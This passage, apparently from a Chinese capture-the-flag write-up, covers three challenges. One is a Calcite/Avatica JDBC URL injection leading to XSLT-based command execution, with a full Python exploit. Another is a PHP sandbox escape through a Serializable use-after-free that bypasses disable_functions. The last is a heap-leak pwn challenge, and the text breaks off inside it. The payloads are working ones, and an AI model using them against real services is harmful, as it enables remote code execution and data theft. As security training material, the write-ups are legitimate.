(
token
)

 
print
(
"[+] coins ="
,
 coins
)

 
print
(
"[*] buy Support Debug Bundle"
)

 buy_support_bundle
(
token
)

 
print
(
"[+] bundle purchased"
)

 
print
(
"[*] leak SHOP_SUPPORT_SEED"
)

 seed 
=
 leak_support_seed
(
token
)

 
print
(
"[+] seed ="
,
 seed
)

 
print
(
"[*] calc staff code"
)

 code 
=
 calc_staff_code
(
seed
,
 user
[
"id"
]
,
 user
[
"username"
]
)

 
print
(
"[+] staff code ="
,
 code
)

 
print
(
"[*] bot /login"
)

 data 
=
 bot_login_staff
(
token
,
 code
)

 
print
(
"[+] bot reply ="
,
 data
[
"reply"
]
)

 
print
(
"[*] leak flag from rules sandbox"
)

 flag 
=
 leak_flag_from_rule_sandbox
(
token
)

 
print
(
"[+] flag ="
,
 flag
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

漏洞总结

这题实际串了三个问题：

1. 不安全的 metadata 反序列化

chat metadata 支持 LangChain 风格对象，且 secret 类型能从环境变量取值，最终导致 SHOP_SUPPORT_SEED 泄露。

2. staff code 设计过于依赖单个环境密钥

拿到 SHOP_SUPPORT_SEED 后，就能离线计算任意用户当天的 staff code，直接完成权限提升。

3. Python 沙箱采用黑名单，且字符串黑名单可被运行时拼接绕过

虽然禁用了：

__globals__

gi_frame

f_locals

但只要写成：

```python
"__glo"
 
+
 
"bals__"

"gi_"
 
+
 
"frame"

"f_"
 
+
 
"locals"
```

再通过 str.format() 做属性访问，就能绕过静态检查，最终读取生成器 frame 的局部变量，拿到 flag。

最终答案

```text
SCTF{human_cas3_the_m@in_pr0blem_not_bot}
```

### great-sql

0x01 题目分析

附件是一个基于 Apache Calcite Avatica 的 Java Web 服务。 程序启动后对外提供一个 HTTP 接口，只接受 POST ，并且每个 JSON 请求被限制为 280 字节 。

核心逻辑在自定义的 ConfigurableJdbcMeta ：

```java
protected
 
Connection
 
createConnection
(
String
 id
,
 
Properties
 info
)
 
throws
 
SQLException
 
{

 
Properties
 copy 
=
 
new
 
Properties
(
)
;

 copy
.
putAll
(
info
)
;

 
String
 backendUrl 
=
 
removeBackendUrl
(
copy
)
;

 
if
 
(
backendUrl 
==
 
null
)
 
{

 
throw
 
new
 
SQLException
(
"Missing backend JDBC URL property: jdbcUrl"
)
;

 
}

 
return
 
super
.
createConnection
(
backendUrl
,
 copy
)
;

}
```

也就是说，客户端发来的：

```json
{

 
"request"
:
"openConnection"
,

 
"connectionId"
:
"xxx"
,

 
"info"
:
{
"jdbcUrl"
:
"..."
}

}
```

里的 info.jdbcUrl 会被服务端直接当成 后端 JDBC URL 使用。

这就是整个题的入口：

客户端可控 JDBC URL → 服务端用该 URL 建立 JDBC 连接。

0x02 漏洞本质

题目启动时显式加载了：

```java
Class
.
forName
(
"org.apache.calcite.jdbc.Driver"
)
;
```

说明服务端 classpath 里已经有 Calcite JDBC 驱动。 因此我们可以把 jdbcUrl 设为：

```text
jdbc:calcite:model=inline:...
```

也就是 Calcite inline model 。

Calcite 的 model 支持注册 Java 类中的静态方法为 SQL 函数，例如：

```yaml
version
:
 
1

schemas
:

 
-
 
name
:
 s
 
functions
:

 
-
 
className
:
 java.lang.System
 
methodName
:
 
"*"
```

这样，在 SQL 里就可以直接调用：

```sql
select
 s
.
setProperty
(
.
.
.
)

select
 s
.
getProperty
(
.
.
.
)
```

换句话说，这题不是传统 Web 漏洞，而是：

Avatica 协议层的 JDBC URL 注入，最终变成了 Calcite SQL 层对任意 classpath 中静态方法的调用。

0x03 环境与目标

Dockerfile 里有两个关键点：

1. flag 不可直接读

```docker
COPY
 bin/flag /flag

chmod 400 /flag
```

服务进程是低权限用户 greatsql 启动的，不能直接读 /flag 。

2. 但是存在 SUID 程序 /readflag

```docker
COPY
 
--from
=
readflag-builder
 /readflag /readflag

chmod 4555 /readflag
```

/readflag 的逻辑很简单，就是以 root 权限打开 /flag 并输出内容。

所以最终目标就明确了：

想办法在 Java 进程里执行 /readflag ，然后把结果带回客户端。

0x04 Avatica 协议交互方式

打这个服务只需要三种请求：

1. openConnection

创建连接，并传入可控的 jdbcUrl

2. createStatement

创建 SQL statement

3. prepareAndExecute

执行 SQL

最小利用流程就是：

```text
openConnection -> createStatement -> prepareAndExecute
```

0x05 利用思路

Step 1：利用 inline model 注册 java.lang.System

先注册 System 类：

```yaml
version
:
 
1

schemas
:
 
[
{
name
:
 s
,
functions
:
 
[
{
className
:
 java.lang.System
,
methodName
:
 
"*"
}
]
}
]
```

这样我们就能在 SQL 中调用：

```sql
select
 s
.
setProperty
(
.
.
.
)

select
 s
.
getProperty
(
.
.
.
)
```

这一步非常关键，因为题目有 280 字节 JSON 长度限制 ，不能直接一次性把完整恶意 XSLT 塞进去。 所以需要先把长字符串拆成多段，分别写进 System 的属性表里，再在后续 SQL 里拼接。

Step 2：利用 XmlFunctions.xmlTransform 执行 XSLT

Calcite 自带一个可注册的静态方法：

```text
org.apache.calcite.runtime.XmlFunctions.xmlTransform
```

它本质上会对输入 XML 应用一段 XSLT。

如果能控制 XSLT，那么就有可能借助 Java/Xalan 的扩展机制执行 Java 方法。

先注册：

```yaml
version
:
 
1

schemas
:
 
[
{
name
:
 s
,
functions
:
 
[

 
{
className
:
 java.lang.System
,
methodName
:
 
"*"
}
,

 
{
className
:
 org.apache.calcite.runtime.XmlFunctions
,
methodName
:
 xmlTransform
}

]
}
]
```

然后在 SQL 中调用：

```sql
select
 s
.
xmlTransform
(
'<a/>'
,
 xslt_payload
)
```

Step 3：开启 Xalan Java extension

默认情况下，JDK 的 XSLT 扩展函数通常是禁用的。 需要先设置系统属性：

```sql
select
 s
.
setProperty
(
'jdk.xml.enableExtensionFunctions'
,
'true'
)
```

这样后续的 XSLT 就可以通过 xalan:// 调用 Java 类。

Step 4：构造 XSLT，调用 Runtime.exec

恶意 XSLT 如下：

```markup
<
stylesheet
 
xmlns
=
"
http://www.w3.org/1999/XSL/Transform
"

 
xmlns:
r
=
"
xalan://java.lang.Runtime
"

 
version
=
"
1
"
>

 
<
template
 
match
=
"
/
"
>

 
<
value-of
 
select
=
"
r:exec(r:getRuntime(),'sh -c /readflag>/tmp/o')
"
/>

 
</
template
>

</
stylesheet
>
```

这里做了两件事：

通过 r:getRuntime() 获取 Runtime 实例

通过 r:exec(...) 执行命令

命令不是直接 /readflag ，而是：

```bash
sh
 
-c
 /readflag
>
/tmp/o
```

原因是：

Runtime.exec 的返回值是 Process ，并不会自动把 stdout 返回给 SQL

所以最稳妥的办法是把 /readflag 的输出重定向到一个文件，例如 /tmp/o

Step 5：把文件内容读回客户端

Calcite/Avatica 的 classpath 里还有一个很好用的类：

```text
org.apache.calcite.avatica.util.Base64
```

它有静态方法：

```text
encodeFromFile(path)
```

因此再注册一次这个类：

```yaml
version
:
 
1

schemas
:
 
[
{
name
:
 s
,
functions
:
 
[

 
{
className
:
 org.apache.calcite.avatica.util.Base64
,
methodName
:
 
"*"
}

]
}
]
```

然后执行：

```sql
select
 s
.
encodeFromFile
(
'/tmp/o'
)
```

这会返回文件内容的 Base64。 客户端再解码即可得到 flag。

0x06 为什么要分块写 XSLT

因为服务端限制：

JSON 字符长度 ≤ 280

UTF-8 字节长度 ≤ 280

而 Avatica 请求本身还要包含：

request

statementId

sql

maxRowsInFirstFrame

所以完整的 XSLT 绝对放不进单个请求。

解决方式是：

先分块写入属性

例如：

```sql
select
 s
.
setProperty
(
'a'
,
'<stylesheet ... 第一段 ...'
)

select
 s
.
setProperty
(
'b'
,
'第二段 ... </stylesheet>'
)
```

再拼起来触发

```sql
select
 s
.
xmlTransform
(
'<a/>'
,
 s
.
getProperty
(
'a'
)
 
||
 s
.
getProperty
(
'b'
)
)
```

这样每个单独请求都能控制在 280 字节以内。

0x07 完整利用链

整体链路如下：

```text
客户端可控 openConnection.info.jdbcUrl
→ 服务端使用该值建立 JDBC 连接
→ 使用 jdbc:calcite:model=inline:...
→ 注册 java.lang.System 为 SQL 函数
→ 设置 jdk.xml.enableExtensionFunctions=true
→ 分块写入恶意 XSLT 到 System properties
→ 注册 XmlFunctions.xmlTransform
→ 触发 XSLT，调用 Runtime.exec("sh -c /readflag>/tmp/o")
→ 注册 Base64 工具类
→ 调用 encodeFromFile('/tmp/o')
→ Base64 解码得到 flag
```

0x08 关键 payload

1. 注册 System

```yaml
version
:
 
1

schemas
:
 
[
{
name
:
 s
,
functions
:
 
[
{
className
:
 java.lang.System
,
methodName
:
 
"*"
}
]
}
]
```

2. 开启扩展函数

```sql
select
 s
.
setProperty
(
'jdk.xml.enableExtensionFunctions'
,
'true'
)
```

3. 恶意 XSLT

```markup
<
stylesheet
 
xmlns
=
"
http://www.w3.org/1999/XSL/Transform
"

xmlns:
r
=
"
xalan://java.lang.Runtime
"
 
version
=
"
1
"
>

<
template
 
match
=
"
/
"
>
<
value-of
 
select
=
"
r:exec(r:getRuntime(),'sh -c /readflag>/tmp/o')
"
/>
</
template
>

</
stylesheet
>
```

4. 触发执行

```sql
select
 s
.
xmlTransform
(
'<a/>'
,
 s
.
getProperty
(
'a'
)
 
||
 s
.
getProperty
(
'b'
)
)
```

5. 读取结果

```sql
select
 s
.
encodeFromFile
(
'/tmp/o'
)
```

0x09 EXP

我最终使用的 exp 如下，能够直接对题目服务打通整条链：

完整脚本： greatsql_exp.py

核心代码如下：

```python
#!/usr/bin/env python3

import
 base64

import
 json

import
 random

import
 string

import
 sys

import
 time

import
 requests

def
 
enc
(
obj
)
:

 
return
 json
.
dumps
(
obj
,
 separators
=
(
","
,
 
":"
)
)

def
 
sql_string
(
s
:
 
str
)
 
-
>
 
str
:

 
return
 
"'"
 
+
 s
.
replace
(
"'"
,
 
"''"
)
 
+
 
"'"

def
 
rand_cid
(
prefix
:
 
str
)
 
-
>
 
str
:

 
return
 prefix 
+
 random
.
choice
(
string
.
ascii_letters
)

class
 
Avatica
:

 
def
 
__init__
(
self
,
 base_url
)
:

 self
.
url 
=
 base_url
.
rstrip
(
"/"
)
 
+
 
"/"

 self
.
session 
=
 requests
.
Session
(
)

 
def
 
post
(
self
,
 obj
,
 quiet
=
False
)
:

 data 
=
 enc
(
obj
)

 r 
=
 self
.
session
.
post
(
self
.
url
,
 data
=
data
,
 headers
=
{
"Content-Type"
:
 
"application/json"
}
,
 timeout
=
10
)

 
if
 
not
 quiet
:

 
print
(
f"[>] 
{
data
}
"
)

 
print
(
f"[<] 
{
r
.
status_code
}
 
{
r
.
text
[
:
220]
}
"
)

 
return
 r
.
json
(
)

 
def
 
open_calcite
(
self
,
 cid
,
 model
)
:

 
return
 self
.
post
(
{

 
"request"
:
 
"openConnection"
,

 
"connectionId"
:
 cid
,

 
"info"
:
 
{
"jdbcUrl"
:
 
"jdbc:calcite:model=inline:"
 
+
 model
}
,

 
}
)

 
def
 
stmt
(
self
,
 cid
)
:

 
return
 self
.
post
(
{
"request"
:
 
"createStatement"
,
 
"connectionId"
:
 cid
}
)
[
"statementId"
]

 
def
 
q
(
self
,
 sid
,
 sql
,
 quiet
=
False
)
:

 
return
 self
.
post
(
{

 
"request"
:
 
"prepareAndExecute"
,

 
"statementId"
:
 sid
,

 
"sql"
:
 sql
,

 
"maxRowsInFirstFrame"
:
 
1
,

 
}
,
 quiet
=
quiet
)

def
 
main
(
)
:

 target 
=
 sys
.
argv
[
1
]

 out_file 
=
 
"/tmp/o"

 a 
=
 Avatica
(
target
)

 cid 
=
 rand_cid
(
"s"
)

 sys_model 
=
 
'version: 1\nschemas: [{name: s,functions: [{className: java.lang.System,methodName: "*"}]}]'

 a
.
open_calcite
(
cid
,
 sys_model
)

 sid 
=
 a
.
stmt
(
cid
)

 a
.
q
(
sid
,
 
"select s.setProperty('jdk.xml.enableExtensionFunctions','true')"
)

 cmd 
=
 
f"sh -c /readflag>
{
out_file
}
"

 xslt 
=
 
(

 
'<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" '

 
'xmlns:r="xalan://java.lang.Runtime" version="1">'

 
'<template match="/"><value-of select="r:exec(r:getRuntime(),\''

 
+
 cmd 
+

 
'\')"/></template></stylesheet>'

 
)

 chunks 
=
 
[
xslt
[
i
:
i 
+
 
150
]
 
for
 i 
in
 
range
(
0
,
 
len
(
xslt
)
,
 
150
)
]

 
for
 i
,
 chunk 
in
 
enumerate
(
chunks
)
:

 key 
=
 
chr
(
ord
(
"a"
)
 
+
 i
)

 a
.
q
(
sid
,
 
f"select s.setProperty('
{
key
}
',
{
sql_string
(
chunk
)
}
)"
)

 cid 
=
 rand_cid
(
"x"
)

 xml_model 
=
 
(

 
'version: 1\nschemas: [{name: s,functions: ['

 
'{className: java.lang.System,methodName: "*"},'

 
'{className: org.apache.calcite.runtime.XmlFunctions,methodName: xmlTransform}]}]'

 
)

 a
.
open_calcite
(
cid
,
 xml_model
)

 sid 
=
 a
.
stmt
(
cid
)

 expr 
=
 
"||"
.
join
(
f"s.getProperty('
{
chr
(
ord
(
'a'
)
 
+
 i
)
}
')"
 
for
 i 
in
 
range
(
len
(
chunks
)
)
)

 a
.
q
(
sid
,
 
f"select s.xmlTransform('<a/>',
{
expr
}
)"
)

 cid 
=
 rand_cid
(
"b"
)

 b64_model 
=
 
'version: 1\nschemas: [{name: s,functions: [{className: org.apache.calcite.avatica.util.Base64,methodName: "*"}]}]'

 a
.
open_calcite
(
cid
,
 b64_model
)

 sid 
=
 a
.
stmt
(
cid
)

 
for
 _ 
in
 
range
(
10
)
:

 time
.
sleep
(
0.3
)

 j 
=
 a
.
q
(
sid
,
 
f"select s.encodeFromFile('
{
out_file
}
')"
,
 quiet
=
True
)

 rows 
=
 j
[
"results"
]
[
0
]
[
"firstFrame"
]
[
"rows"
]

 
if
 rows 
and
 rows
[
0
]
 
and
 rows
[
0
]
[
0
]
:

 
print
(
base64
.
b64decode
(
rows
[
0
]
[
0
]
)
.
decode
(
errors
=
"replace"
)
)

 
return

# ...
```

运行方式：

```bash
python3 greatsql_exp.py http://HOST:PORT/
```

0x0A 本地复现结果

本地对附件环境复现后，成功读到占位 flag：

```text
flag{replace_flag_here}
```

说明整条利用链是通的。 远程环境下直接运行同一个 exp 即可拿到真实 flag。

0x0B 漏洞总结

这题的本质不是单点 bug，而是一条组合利用链：

Avatica 服务错误地信任客户端传入的 jdbcUrl

Calcite inline model 允许注册任意 classpath 静态方法为 SQL 函数

XmlFunctions.xmlTransform + Xalan extension 可形成命令执行

服务存在 SUID /readflag ，使 RCE 可以稳定转化为 flag 读取

Base64.encodeFromFile 提供了非常方便的数据回显通道

所以最终是一个很典型的：

JDBC URL 注入 → Calcite model abuse → SQL function abuse → XSLT Java extension RCE → SUID 读 flag

0x0C 一句话结论

题目的解法核心就是：

利用可控 jdbc:calcite:model=inline: 注册 Java 静态方法为 SQL 函数，借助 XmlFunctions.xmlTransform 执行带 xalan://java.lang.Runtime 的恶意 XSLT，调用 /readflag 并通过 Base64.encodeFromFile 把 flag 读回。

### phpstilAlive

题目信息

题目：phpstilAlive

描述：php sandbox!!

目标： http://web-26d72b9c20.adworld.xctf.org.cn/

Flag： flag{WKIv9h0NOdC2oSEND3RrXNnGr8Pt5lNE}

初始观察

首页是一个在线 PHP 运行器，表单字段为 code ，提交后会执行 PHP 并在 <pre class="out"> 中回显输出。

普通代码可以执行：

```php
<?php

echo
 
'OK:'
;

echo
 
1
 
+
 
2
;

?>
```

输出：

```text
OK:3
```

读取源码

虽然 file_get_contents 等函数被禁用，但 include 没有被禁用，可以用 php://filter 读取源码：

```php
<?php

include
 
'php://filter/convert.base64-encode/resource=index.php'
;

?>
```

解码后核心逻辑如下：

```php
function snippet_is_blocked(string $code): bool
{
 $blocked_names = [
 'arrayiterator' => true,
 'arrayobject' => true,
 'dateinterval' => true,
 'datetime' => true,
 'datetimeimmutable' => true,
 'dateperiod' => true,
 'hashcontext' => true,
 'multipleiterator' => true,
 'recursivearrayiterator' => true,
 'spldoublylinkedlist' => true,
 'splheap' => true,
 'splmaxheap' => true,
 'splminheap' => true,
 'splobjectstorage' => true,
 'weakmap' => true,
 'weakreference' => true,
 ];

 $blocked_calls = [
 'date_create' => true,
 'date_create_immutable' => true,
 'date_diff' => true,
 'date_interval_create_from_date_string' => true,
 'prev' => true,
 'session_start' => true,
 'session_unset' => true,
 'settype' => true,
 'spl_autoload_register' => true,
 'spl_autoload_unregister' => true,
 'call_user_func' => true,
 'call_user_func_array' => true,
 ];

 $tokens = token_get_all("<?php\n" . $code);
 ...
}
```

执行前会做 token 黑名单检查，然后 eval($code) ：

```php
if
 
(
snippet_is_blocked
(
$code
)
)
 
{

 
return
 
"input rejected\n"
;

}

ob_start
(
)
;

try
 
{

 
eval
(
$code
)
;

}
 
catch
 
(
Throwable
 
$e
)
 
{

 
echo
 
get_class
(
$e
)
,
 
': '
,
 
$e
->
getMessage
(
)
,
 
"\n"
;

}
```

环境信息

探测配置：

```php
<?php

echo
 
'cwd='
 
.
 
getcwd
(
)
 
.
 
"\n"
;

echo
 
'disable='
 
.
 
ini_get
(
'disable_functions'
)
 
.
 
"\n"
;

echo
 
'open_basedir='
 
.
 
ini_get
(
'open_basedir'
)
 
.
 
"\n"
;

echo
 
'disable_classes='
 
.
 
ini_get
(
'disable_classes'
)
 
.
 
"\n"
;

echo
 
'version='
 
.
 
PHP_VERSION
 
.
 
"\n"
;

echo
 
'sapi='
 
.
 
PHP_SAPI
 
.
 
"\n"
;

?>
```

关键结果：

```text
cwd=/var/www/html
open_basedir=/var/www/html:/tmp
disable_classes=DateInterval
version=8.4.22
sapi=apache2handler
```

大量危险函数被禁用，包括：

```text
system, exec, shell_exec, passthru, proc_open, popen,
file_get_contents, file_put_contents, fopen, readfile,
scandir, glob, chmod, chown, copy, rename, symlink, curl_exec ...
```

题目文件线索

/var/www/html 只有 index.php 。 /tmp 下有部署残留：

```text
/tmp/tmp_installers/.../scene_file/.../pushflag.sh
```

读取 pushflag.sh ：

```php
<?php

include
 
'php://filter/convert.base64-encode/resource=/tmp/tmp_installers/.../pushflag.sh'
;

?>
```

脚本内容：

```bash
#!/bin/sh

set
 
-eu

FLAG_FILE
=
"/lfag-9f1d7c2e-6a2c-4e54-9d7e-6cb10c4b8f9a"

if
 
[
 
"
$#
"
 
-ne
 
1
 
]
;
 
then

 
echo
 
"usage: 
$0
 <flag>"
 
>
&2

 
exit
 
2

fi

printf
 
'%s\n'
 
"
$1
"
 
>
 
"
$FLAG_FILE
"

chown
 root:root 
"
$FLAG_FILE
"

chmod
 0400 
"
$FLAG_FILE
"
```

所以 flag 文件路径是：

```text
/lfag-9f1d7c2e-6a2c-4e54-9d7e-6cb10c4b8f9a
```

但 PHP 被 open_basedir 限制，且 flag 为 root 0400，普通文件读不可行。

绕过源码黑名单

黑名单只检查用户提交的第一层源码，不递归检查运行时生成的代码。

因此可以二次 eval：

```php
<?php

eval
(
base64_decode
(
'ZWNobyAiT0tcbiI7'
)
)
;

?>
```

解码后实际执行：

```php
echo
 
"OK\n"
;
```

这个技巧可以绕过 DateInterval 、 WeakMap 、 call_user_func 等 token 级过滤，但绕不过 disable_functions 。

选择利用方向

最开始尝试了公开的 TimeAfterFree PHP 8 sandbox escape，但目标配置了：

```text
disable_classes=DateInterval
```

在这个环境里， new DateInterval('PT0S') 得到的是空壳对象：

```text
object(DateInterval)#1 (0) {
}
```

TimeAfterFree 依赖 DateInterval 的内部字段作为读写原语，因此原版不适配。

最终使用 PHP Serializable var_hash UAF 方向。这个漏洞可以在 PHP 8.x 中通过自定义 Serializable 类触发，并绕过 disable_functions 找回原始 zif_system handler。

核心触发类：

```php
class
 
C
 
implements
 
Serializable
 
{

 
function
 
serialize
(
)
:
 
string
 
{

 
return
 
''
;

 
}

 
function
 
unserialize
(
string
 
$d
)
:
 
void
 
{

 
unserialize
(
$d
)
->
x
 
=
 
0
;

 
}

}
```

漏洞点是 Serializable::unserialize() 中递归调用 unserialize() 会复用外层 var_hash。内部反序列化出的 stdClass 属性表扩容后，外层 R:N 引用仍能指向被释放的 bucket，从而构造 UAF。

利用流程：

构造 stdClass 8 个属性，填满初始 property HashTable。

在 C::unserialize() 里给对象新增 x 属性，触发 8 -> 16 扩容并释放旧 arData。

用字符串 spray 回收释放块。

通过 stale R:4..R:11 构造 heap leak 和任意读。

扫描 heap 中的 Closure 对象，定位 closure_handlers 、 zend_ce_closure 。

扫描 executor globals，定位 function_table 和 symbol_table 。

从 standard module 的静态函数表中找原始 zif_system ，绕过 disable_functions 。

构造 fake Closure，调用 system() 。

工作区里的 mad_min.php 是压缩后的 exploit，默认命令为：

```php
$cmd
=
'id'
;
```

使用 submit_php.py 提交：

```powershell
Get-Content
 
-
Raw 
.
\mad_min
.
php 
|
 python 
.
\submit_php
.
py 
--
raw
```

成功执行命令：

```text
R
H
O
F
S
GO
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

读取 Flag

先用 RCE 枚举根目录：

```bash
ls
 
-la
 /
```

关键文件：

```text
-r-------- 1 root root 39 Jun 14 07:03 lfag-9f1d7c2e-6a2c-4e54-9d7e-6cb10c4b8f9a
-rwsr-xr-x 1 root root 14552 Jun 11 07:50 readflag
```

直接 cat /lfag-... 权限不足：

```text
Permission denied
```

但 /readflag 是 root SUID，执行即可：

```php
$cmd
=
'/readflag'
;
```

输出：

```text
R
H
O
F
S
GO
flag{WKIv9h0NOdC2oSEND3RrXNnGr8Pt5lNE}
```

复现文件

当前工作区保留了两个主要文件：

submit_php.py ：POST 提交器，负责提交 code 并抽取 <pre class="out"> 。

mad_min.php ：压缩后的 PHP 8.x Serializable var_hash UAF 利用代码。

注意目标对 code 字段有约 16KB 到 20KB 的实际长度限制，原版公开 PoC 过大，提交后字段会被置空；所以这里使用压缩版 exploit。

## PWN

### CHAOS;HEAD

题目名称为 CHAOS_HEAD ，类型是 Pwn。整体利用方式是：先通过 SQL 事务状态和 snapshot 状态的不一致制造堆泄露，再利用 LOAD SNAPSHOT DATA 对后方 writer 对象进行覆盖，最后把 writer+0x40 的函数指针改成 setcontext+0x3d ，完成堆上栈迁移并执行 ORW 读取 flag。

附件目录中主要文件如下：

```text
ok
ld-linux-x86-64.so.2
libc.so.6
libstdc++.so.6
libseccomp.so.2
libm.so.6
libgcc_s.so.1
```

其中 ok 是主程序，程序指定解释器为同目录下的 ./ld-linux-x86-64.so.2 ，因此本地调试时需要在题目目录中运行，保证加载附件给出的 libc 和相关动态库。

首先查看文件类型和保护情况：

程序为 64 位 ELF，开启 PIE，并且被 stripped。同时可以看到 FULL RELRO、Canary、NX、PIE 都开启，因此普通的栈溢出覆盖返回地址、GOT 劫持等思路都不太现实。

进一步通过字符串和动态符号可以看到程序使用了 libseccomp ：

再使用 seccomp-tools dump ./ok 查看 syscall 过滤规则，可以确认程序限制了 execve 和 execveat ：

也就是说，即使后面能够控制 RIP，也不能简单执行 system("/bin/sh") 或者 execve("/bin/sh") 。最终利用目标需要改为 ORW，即通过 open/read/write 直接读取 flag 文件。

程序启动后进入一个自定义命令解释器，提供了类似数据库、脚本和快照混合的功能。直接输入 help 可以看到支持的命令：

通过字符串也可以看到大量命令关键字：

```text
SQL
SCRIPT
BEGIN
SAVEPOINT
COMMIT
ROLLBACK
CHECKPOINT
LOAD SNAPSHOT
DUMP SNAPSHOT
CONFIG
EXIT
```

其中比较关键的是三组功能。第一组是 SQL 相关功能，程序内部实现了一个简化数据库，支持建表、插入、删除和查询。在 IDA 的字符串窗口中能看到 SQL 解析和报错相关字符串：

第二组是事务相关功能：

```text
BEGIN
SAVEPOINT
ROLLBACK
COMMIT
CHECKPOINT
```

这些命令会影响 SQL 对象、索引对象和事务日志对象的生命周期。

第三组是 snapshot 相关功能。在 IDA 字符串中可以看到 snapshot opened 、 snapshot bytes 、 snapshot data 、 snapshot cleared 等字符串：

snapshot 功能内部维护了一个 writer 对象。正常情况下， DUMP SNAPSHOT 会通过 writer 结构体中的函数指针输出 snapshot 内容。后面控制流劫持的位置也正是这个 writer 函数指针。

本题的漏洞点可以理解为 SQL 事务状态和 snapshot 状态之间出现了不一致。正常情况下，SQL 表、事务日志、索引结构和 snapshot writer 应该保持同步。但是通过大量嵌套的 BEGIN 、 SAVEPOINT 、 CHECKPOINT 、 ROLLBACK ，再配合 SQL 插入和删除操作，可以让程序进入一个异常事务状态。

关键触发点是重复插入主键 id=8 ：

```sql
SQL
 
INSERT
 
INTO
 t 
(
id
,
v
,
name
)
 
VALUES
 
(
8
,
-
2
,
''
)
;
```

第一次插入 id=8 后，事务和索引中已经记录了这一行。随后打开 snapshot：

```text
LOAD SNAPSHOT OPEN
LOAD SNAPSHOT DATA 4142434445464748
```

再一次插入相同主键 id=8 ：

```sql
SQL
 
INSERT
 
INTO
 t 
(
id
,
v
,
name
)
 
VALUES
 
(
8
,
-
2
,
''
)
;
```

此时会触发主键冲突路径。这个异常路径没有正确维护 snapshot 相关对象的状态，导致 snapshot 的长度或者数据范围被污染。表现出来的效果是：执行 DUMP SNAPSHOT 时，程序本来应该只输出很短的 snapshot 数据，但实际会泄露出大约 0x1000 字节的堆内容。

利用链第一阶段可以概括为：

```text
构造 SQL 表
 ↓
通过 BEGIN / SAVEPOINT / CHECKPOINT / ROLLBACK 调整事务状态
 ↓
插入 id=8
 ↓
打开 snapshot
 ↓
再次插入 id=8 触发冲突
 ↓
snapshot 状态被污染
 ↓
DUMP SNAPSHOT 泄露堆数据
```

为了验证第一次泄露，可以先生成一个只触发泄露、不进入最终 ORW 的 stage1.txt ：

```python
A 
=
 
lambda
 n
:
 
"A"
 
*
 n
cmds 
=
 
[

 
"SQL CREATE TABLE t (id INT PRIMARY KEY, v INT, name TEXT);"
,

 
"BEGIN"
,

 
"SAVEPOINT"
,

 
f"SQL INSERT INTO t (id,v,name) VALUES (2,-1,'
{
A
(
500
)
}
');"
,

 
"SAVEPOINT"
,

 
"SAVEPOINT"
,

 
"SAVEPOINT"
,

 
"BEGIN"
,

 
f"SQL INSERT INTO t (id,v,name) VALUES (9,-1,'
{
A
(
2000
)
}
');"
,

 
"CHECKPOINT"
,

 
"CHECKPOINT"
,

 
"CHECKPOINT"
,

 
"CHECKPOINT"
,

 
"ROLLBACK"
,

 
f"SQL INSERT INTO t (id,v,name) VALUES (5,-2,'
{
A
(
2000
)
}
');"
,

 
"BEGIN"
,

 
"SQL CREATE TABLE t (id INT PRIMARY KEY, v INT, name TEXT);"
,

 
"SAVEPOINT"
,

 
"SQL SELECT * FROM t ORDER BY id;"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (6,-2,'A');"
,

 
"BEGIN"
,

 
"SAVEPOINT"
,

 
"ROLLBACK"
,

 
"BEGIN"
,

 
"BEGIN"
,

 
"ROLLBACK"
,

 
f"SQL INSERT INTO t (id,v,name) VALUES (3,-2,'
{
A
(
500
)
}
');"
,

 
"CHECKPOINT"
,

 
"SQL DELETE FROM t WHERE id = 6;"
,

 
"CHECKPOINT"
,

 
"BEGIN"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (8,-2,'');"
,

 
"CHECKPOINT"
,

 
"COMMIT"
,

 
'SCRIPT a="'
 
+
 
"B"
 
*
 
256
 
+
 
'"'
,

 
"LOAD SNAPSHOT OPEN"
,

 
"LOAD SNAPSHOT DATA 4142434445464748"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (8,-2,'');"
,

 
"DUMP SNAPSHOT"
,

]

open
(
"stage1.txt"
,
 
"w"
)
.
write
(
"\n"
.
join
(
cmds
)
 
+
 
"\n"
)
```

运行后可以看到，程序在打开 snapshot 并写入 8 字节后，再次插入 id=8 会触发 insert conflict ，之后 DUMP SNAPSHOT 输出的已经不是原本写入的 4142434445464748 ，而是很长一段 hex 数据：

这里可以进一步动调验证。由于程序开启了 PIE，需要先在 gdb/pwndbg 中查看 vmmap ，找到 ok 的 PIE 基址。本地调试时， offset 为 0 的映射段起始地址为 0x555555554000 ，因此这里的 PIE base 为：

```text
0x555555554000
```

接着在 IDA 中定位 DUMP SNAPSHOT 的处理逻辑。通过搜索 snapshot data: 、 DUMP 、 SNAPSHOT 等字符串，可以定位到 snapshot 输出函数及其调用点。在汇编中能看到关键的间接调用：

```text
call qword ptr [rax+40h]
```

对应静态偏移为 0x106b5 ：

因此在 gdb 中可以断在 PIE_BASE + 0x106b5 ，也就是：

```text
delete breakpoints
set $pie = 0x555555554000
b *($pie + 0x106b5)
run < stage1.txt
```

同时也可以把输出重定向到 out.txt ，用 Python 统计 snapshot data 的长度：

```python
import
 re

data 
=
 
open
(
"out.txt"
,
 
"rb"
)
.
read
(
)

m 
=
 re
.
search
(
rb"snapshot data: ([0-9a-f]+)"
,
 data
)

if
 
not
 m
:

 
print
(
"no snapshot data found"
)

 exit
(
)

hexdata 
=
 m
.
group
(
1
)

leak 
=
 
bytes
.
fromhex
(
hexdata
.
decode
(
)
)

print
(
"hex length ="
,
 
len
(
hexdata
)
)

print
(
"byte length ="
,
 
len
(
leak
)
)

print
(
"head ="
,
 hexdata
[
:
64
]
)

print
(
"tail ="
,
 hexdata
[
-
64
:
]
)
```

从结果可以看到，hex 长度为 8192 ，换算成原始字节长度正好是 4096 ，即 0x1000 字节，说明 snapshot 输出长度已经被污染：

在第一次 DUMP SNAPSHOT 的间接调用前断下后，还可以直接观察寄存器。此时 RIP 停在 call qword ptr [rax+0x40] ， RDI 是 snapshot data 指针， RSI 是输出长度， RDX 指向 _IO_2_1_stdout_ 。图中 RSI = 0x1000 ，说明程序这次准备输出 0x1000 字节：

这一步说明 DUMP SNAPSHOT 确实形成了堆泄露原语，泄露数据中包含 heap 指针、snapshot data 指针、snapshot writer 附近指针、libc 中 _IO_2_1_stdout_ 指针以及 writer 原本的函数指针，从而可以同时解决 heap 和 libc 地址随机化问题。

拿到泄露后，将 DUMP SNAPSHOT 输出的十六进制字符串还原为字节数组：

```python
m 
